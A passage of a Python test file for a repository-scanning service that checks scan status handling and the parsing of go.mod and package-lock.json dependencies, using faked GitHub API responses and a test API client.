        monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_json)

    # 1. Three eligible files with repo_max_files=1 -> partial
    _install_fake(
        [
            {"path": "a.py", "type": "blob", "size": 12},
            {"path": "b.py", "type": "blob", "size": 12},
            {"path": "c.py", "type": "blob", "size": 12},
        ]
    )
    rt_capped = build_runtime(_settings(tmp_path / "cap", repo_max_files=1))
    rep_capped = asyncio.run(rt_capped.repo_scanner_service.scan_repository("acme/caprepo"))
    assert rep_capped.scan_status == "partial"
    assert any("limit" in r.lower() or "cap" in r.lower() or "partial" in r.lower() for r in rep_capped.recommendations)

    # 2. All eligible files analyzed -> completed
    rt_full = build_runtime(_settings(tmp_path / "full", repo_max_files=10))
    rep_full = asyncio.run(rt_full.repo_scanner_service.scan_repository("acme/caprepo"))
    assert rep_full.scan_status == "completed"

    # 3. Zero eligible files -> partial + UNKNOWN risk
    _install_fake([{"path": "assets/logo.png", "type": "blob", "size": 1200}])
    rt_zero = build_runtime(_settings(tmp_path / "zero"))
    rep_zero = asyncio.run(rt_zero.repo_scanner_service.scan_repository("acme/caprepo"))
    assert rep_zero.scan_status == "partial"
    assert rep_zero.risk_summary.risk_category.value == "UNKNOWN"

    # 4. File fetch failure during scan -> partial
    _install_fake(
        [
            {"path": "a.py", "type": "blob", "size": 12},
            {"path": "b.py", "type": "blob", "size": 12},
        ],
        fail_paths={"b.py"},
    )
    rt_err = build_runtime(_settings(tmp_path / "err"))
    rep_err = asyncio.run(rt_err.repo_scanner_service.scan_repository("acme/caprepo"))
    assert rep_err.scan_status == "partial"


def test_go_indirect_and_package_lock_multiversion_persistence(
    tmp_path: Path, monkeypatch
) -> None:
    """M11.1-07: Parse go.mod // indirect and persist multiple versions of the same package in lockfiles."""
    from core.domain_intel.network import SafeHttpJsonResult

    go_mod = (
        "module github.com/acme/svc\n"
        "require (\n"
        "\tgithub.com/gin-gonic/gin v1.9.1\n"
        "\tgolang.org/x/sys v0.20.0 // indirect\n"
        ")"
    )
    go_deps = parse_dependency_manifest("go.mod", go_mod)
    assert {(d.package_name, d.normalized_version) for d in go_deps} == {
        ("github.com/gin-gonic/gin", "1.9.1"),
        ("golang.org/x/sys", "0.20.0"),
    }

    pkg_lock = json.dumps(
        {
            "lockfileVersion": 3,
            "packages": {
                "": {"name": "demo"},
                "node_modules/lodash": {"version": "4.17.21"},
                "node_modules/legacy-lib/node_modules/lodash": {"version": "4.17.20"},
                "node_modules/another-lib/node_modules/lodash": {"version": "4.17.21"},
            },
        }
    )
    lock_deps = parse_dependency_manifest("package-lock.json", pkg_lock)
    lodash_vers = sorted(d.declared_version for d in lock_deps if d.package_name == "lodash")
    assert lodash_vers == ["4.17.20", "4.17.21"]

    obs = to_vulnerability_observations(repo_full_name="acme/svc", dependencies=lock_deps)
    assert sorted(o.version for o in obs) == ["4.17.20", "4.17.21"]

    async def fake_json(url: str, **kwargs):
        headers = kwargs.get("headers") or {}
        if headers.get("Accept") == "application/vnd.github.raw+json":
            return SafeHttpJsonResult(ok=False, status_code=404)
        if url.endswith("/repos/acme/deps"):
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={"default_branch": "main", "private": False, "size": 5},
            )
        if "/git/trees/" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={
                    "truncated": False,
                    "tree": [
                        {"path": "go.mod", "type": "blob", "size": len(go_mod)},
                        {"path": "package-lock.json", "type": "blob", "size": len(pkg_lock)},
                    ],
                },
            )
        if "/contents/go.mod" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={"encoding": "base64", "content": base64.b64encode(go_mod.encode()).decode("ascii")},
            )
        if "/contents/package-lock.json" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={"encoding": "base64", "content": base64.b64encode(pkg_lock.encode()).decode("ascii")},
            )
        return SafeHttpJsonResult(ok=False, status_code=404)

    monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_json)
    rt = build_runtime(_settings(tmp_path / "deps_e2e"))
    app = create_app(runtime=rt)
    client = TestClient(app)
    hdrs = {"X-API-Key": "alpha-key-1234567890"}
    res = client.post("/repos/scan", headers=hdrs, json={"target": "acme/deps"})
    assert res.status_code == 200
    sid = res.json()["scan_id"]

    api_deps = client.get(f"/repos/scans/{sid}/dependencies", headers=hdrs).json()
    assert api_deps["total"] == 4
    npm_lodash = sorted(
        item["declared_version"]
        for item in api_deps["items"]
        if item["package_name"] == "lodash"
    )
    assert npm_lodash == ["4.17.20", "4.17.21"]
    go_pkgs = {item["package_name"] for item in api_deps["items"] if item["ecosystem"] == "go"}
    assert go_pkgs == {"github.com/gin-gonic/gin", "golang.org/x/sys"}
